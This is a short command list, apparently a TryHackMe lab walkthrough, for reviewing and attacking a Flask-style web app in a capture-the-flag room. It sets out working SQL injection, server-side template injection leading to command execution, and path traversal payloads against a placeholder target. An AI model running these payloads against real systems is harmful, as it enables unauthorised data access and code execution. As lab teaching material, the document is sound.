# TryHackMe - Web Frameworks: Code Review
# Commands used in the room. Replace TARGET_IP with the machine IP.
# Author: Gresa Hisa

# 1. Connect to the machine
ssh analyst@TARGET_IP
cd ~/vaultkeeper

# 2. Search the source code for dangerous functions
grep -rnE --include="*.py" "cursor\.execute|render_template_string|send_file|os\.path\.join" .

# 3. Log in and save the session cookie
curl -s -c jar --data "username=analyst&password=vaultkeeper" "http://TARGET_IP:8080/login"
cat jar

# 4. Flag 1: SQL injection
curl -s -b jar --get "http://TARGET_IP:8080/search" --data-urlencode "q=' UNION SELECT flag, flag FROM system_flags-- -" | grep -oE 'THM\{[^}]+\}' | sort -u

# 5. Check for SSTI
curl -s -b jar --get "http://TARGET_IP:8080/search" --data-urlencode "q={{7*7}}" | grep -oE 'Results for: [0-9]+'

# 6. Flag 2: SSTI to command execution
curl -s -b jar --get "http://TARGET_IP:8080/search" --data-urlencode "q={{ cycler.__init__.__globals__.os.popen('printenv FLAG2').read() }}" | grep -oE 'THM\{[^}]+\}'

# 7. Flag 3: path traversal
curl -s -b jar "http://TARGET_IP:8080/files/download?file=../../../flag3.txt"
